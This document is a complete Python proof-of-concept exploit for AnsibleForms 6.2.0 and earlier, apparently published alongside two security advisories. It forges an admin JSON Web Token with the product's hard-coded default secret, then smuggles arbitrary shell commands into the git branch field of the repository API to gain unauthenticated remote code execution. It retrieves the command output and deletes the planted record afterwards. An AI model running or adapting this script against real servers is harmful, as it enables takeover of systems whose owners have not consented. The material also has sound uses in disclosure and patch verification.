#!/usr/bin/env python3
"""
AnsibleForms <= 6.2.0 Remote Code Execution PoC

Author: Blai Peidro (@blaipr)

Chains two vulnerabilities for unauthenticated RCE:

  Advisory 1 (GHSA-g27f-cjvv-42rf / CVE-2026-73969) - Authentication bypass via default JWT secret
    - server/config/auth.config.js: secret falls back to a hard-coded default
    - server/src/auth/auth_jwt.js: JWT strategy trusts payload without DB lookup
    - server/src/lib/middleware.js: roles/options read directly from token claims

  Advisory 2 (GHSA-56pr-p4x6-mwm6 / CVE-2026-73968) - OS command injection in git operations
    - server/src/models/repo.model.js: unsanitized interpolation into shell commands
    - server/src/lib/cmd.js: spawn(..., {shell: true}) interprets metacharacters
"""

import argparse
import base64
import hashlib
import hmac
import json
import re
import ssl
import sys
import time
import urllib.error
import urllib.request


# Hard-coded fallback from server/config/auth.config.js line 2
DEFAULT_SECRET = "j6fz%Q9S2YJC?x|u"
DEFAULT_ISSUER = "ansibleforms"
PROBE_USERNAME = "__af_vuln_probe__"

# Markers to delimit injected command output within git's noisy stderr/stdout
OUTPUT_START = "___AF_POC_START___"
OUTPUT_END = "___AF_POC_END___"


def _b64url(raw: bytes) -> bytes:
    """Base64url-encode without padding."""
    return base64.urlsafe_b64encode(raw).rstrip(b"=")


def forge_token(secret: str, issuer: str) -> str:
    """Advisory 1: forge an admin JWT signed with the default secret.

    A JWT has three parts: header.payload.signature, each base64url-encoded.
    We build the header and payload, then sign with HMAC-SHA256 using the
    known secret. The server trusts this token without any database lookup,
    so we get full admin access.
    """
    header = {"alg": "HS256", "typ": "JWT"}
    now = int(time.time())
    payload = {
        "user": {
            "username": PROBE_USERNAME,
            "type": "local",
            "roles": ["admin"],
            "options": {
                "showSettings": True,
                "showDesigner": True,
                "showLogs": True,
                "allowBackupOps": True,
                "allowScheduledJobs": True,
                "allowStoredJobs": True,
            },
        },
        "access": True,
        "iss": issuer,
        "iat": now,       # issued at
        "exp": now + 600,  # expires in 10 minutes
    }
    # JWT format: base64url(header) + "." + base64url(payload)
    signing_input = (
        _b64url(json.dumps(header, separators=(",", ":")).encode())
        + b"."
        + _b64url(json.dumps(payload, separators=(",", ":")).encode())
    )
    # Sign with HMAC-SHA256 using the hard-coded secret
    sig = hmac.new(secret.encode(), signing_input, hashlib.sha256).digest()
    return (signing_input + b"." + _b64url(sig)).decode()


def http_request(method, url, token=None, json_data=None, ctx=None):
    """Send an HTTP request and return (status, body). Returns (None, b"") on connection failure."""
    req = urllib.request.Request(url, method=method)
    if token:
        req.add_header("Authorization", "Bearer " + token)
    if json_data:
        req.add_header("Content-Type", "application/json")
        req.data = json.dumps(json_data).encode()

    try:
        with urllib.request.urlopen(req, timeout=15, context=ctx) as resp:
            return resp.status, resp.read(65536)
    except urllib.error.HTTPError as e:
        return e.code, e.read(65536) if hasattr(e, "read") else b""
    except Exception:
        return None, b""


def extract_output(raw_output):
    """Extract the injected command output from between the markers.

    The git clone process produces noisy stderr (progress bars, warnings, etc).
    We wrap the injected command with unique markers so we can reliably find
    our output in the noise.
    """
    match = re.search(
        re.escape(OUTPUT_START) + r"\n(.*?)\n" + re.escape(OUTPUT_END),
        raw_output,
        re.DOTALL,
    )
    if match:
        return match.group(1).strip()
    return None


def poll_repo_output(base, repo_name, token, ctx, attempts=10, interval=2):
    """Poll the repository list API until clone finishes and output is available.

    The clone runs asynchronously on the server. We poll until the status
    changes to "success" or "failed" and the output field is populated.
    Uses the list endpoint (GET /repository) instead of the detail endpoint
    (GET /repository/:name) because the detail endpoint caches the record
    at creation time, before the background clone writes its output.
    """
    for i in range(attempts):
        if i > 0:
            time.sleep(interval)
        status, body = http_request(
            "GET", f"{base}/api/v2/repository", token, ctx=ctx
        )
        if status != 200:
            continue
        try:
            data = json.loads(body)
            records = data.get("records", data) if isinstance(data, dict) else data
        except (json.JSONDecodeError, ValueError):
            continue
        for repo in records:
            if repo.get("name") == repo_name:
                repo_status = repo.get("status")
                output = repo.get("output")
                if repo_status in ("success", "failed") and output:
                    return repo_status, output
                break
    return None, None


def cleanup(base, repo_name, token, ctx):
    """Delete the PoC repository record from the target."""
    http_request("DELETE", f"{base}/api/v2/repository/{repo_name}", token, ctx=ctx)


def run_exploit(args):
    """Run the full exploit chain: connect, forge token, inject command, retrieve output."""
    base = args.url.rstrip("/")

    if not base.startswith("http://") and not base.startswith("https://"):
        print("[-] URL must start with http:// or https://")
        return 2

    # Disable SSL verification (targets often use self-signed certificates)
    ctx = None
    if base.startswith("https"):
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE

    # Step 1: verify target is reachable and is AnsibleForms
    print(f"[*] Connecting to {base} ...")
    status, body = http_request("GET", f"{base}/api/v2/version", None, None, ctx)
    if status is None:
        print("[-] Failed to connect")
        return 2
    if status != 200:
        print(f"[-] Unexpected response (HTTP {status}) - is this AnsibleForms?")
        return 2

    try:
        data = json.loads(body)
    except (json.JSONDecodeError, ValueError):
        print("[-] Response is not JSON - target does not appear to be AnsibleForms")
        return 2

    version = data.get("version")
    if not version:
        print("[-] No version field in response - target does not appear to be AnsibleForms")
        return 2

    print(f"[+] AnsibleForms {version} detected")

    parts = version.split(".")
    try:
        major, minor, patch = int(parts[0]), int(parts[1]), int(parts[2])
        if (major, minor, patch) > (6, 2, 0):
            print(f"[-] Version {version} is likely patched (> 6.2.0)")
            return 2
    except (ValueError, IndexError):
        print(f"[*] Could not parse version '{version}', proceeding anyway")

    # Step 2: forge admin token and validate
    if args.token:
        token = args.token
        print("[*] Using provided token")
    else:
        token = forge_token(args.secret, args.issuer)
        print("[*] Forged admin JWT with default secret")

    # Validate the token by calling a protected endpoint
    status, _ = http_request("GET", f"{base}/api/v2/profile", token, None, ctx)
    if status is None:
        print("[-] Failed to validate token - connection error")
        return 2
    if status == 401:
        print("[-] Token rejected (secret may have been changed)")
        return 2
    if status != 200:
        print(f"[-] Unexpected response validating token (HTTP {status})")
        return 2
    print("[+] Token accepted")

    # Step 3: Advisory 2 - inject command via repository clone
    cmd = args.cmd
    repo_name = f"af_poc_{int(time.time())}"

    # The server runs: git clone -b <branch> <uri> -- meaning our branch value
    # is interpolated directly into a shell command. We terminate the git command
    # with ";", run our payload wrapped in output markers, and comment out the
    # rest of the line with "#".
    injected_cmd = (
        f"sh -c 'echo {OUTPUT_START}; {cmd} 2>&1; echo {OUTPUT_END}'"
    )
    malicious_branch = f"main; {injected_cmd} #"

    payload = {
        "name": repo_name,
        "uri": "https://example.invalid/poc.git",
        "branch": malicious_branch,
        "description": "PoC test repository",
        "useForForms": False,
        "useForPlaybooks": False,
    }

    print(f"[*] Injecting: {cmd}")
    status, body = http_request("POST", f"{base}/api/v2/repository", token, payload, ctx)
    if status is None:
        print("[-] Connection lost during injection")
        return 2
    if status == 403:
        print("[-] Forbidden - token may lack admin privileges")
        cleanup(base, repo_name, token, ctx)
        return 2
    if status not in (200, 201):
        print(f"[-] Failed to create repository (HTTP {status})")
        cleanup(base, repo_name, token, ctx)
        return 2

    # Step 4: poll the repo API for clone output
    repo_status, raw_output = poll_repo_output(base, repo_name, token, ctx)

    if raw_output:
        output = extract_output(raw_output)
        if output:
            print(f"[+] Output:\n\n{output}\n")
        else:
            print("[*] Clone finished but markers not found in output")
            print(f"[*] Raw output:\n{raw_output}")
    else:
        print("[-] No output captured (timed out waiting for clone)")

    # Step 5: cleanup
    cleanup(base, repo_name, token, ctx)

    return 0


def main():
    """Parse arguments and run the exploit."""
    ap = argparse.ArgumentParser(
        description="AnsibleForms <= 6.2.0 - Unauthenticated RCE PoC"
    )
    ap.add_argument("--url", required=True, help="Target URL (e.g. https://host:8443)")
    ap.add_argument("--cmd", default="id", help="Command to run (default: id)")
    ap.add_argument("--token", default=None, help="Use a valid JWT instead of forging")
    ap.add_argument("--secret", default=DEFAULT_SECRET, metavar="SECRET",
                     help="JWT secret (default: hard-coded from source)")
    ap.add_argument("--issuer", default=DEFAULT_ISSUER, help="JWT issuer (default: ansibleforms)")
    if len(sys.argv) == 1:
        ap.print_help()
        return 1
    args = ap.parse_args()
    return run_exploit(args)


if __name__ == "__main__":
    sys.exit(main())
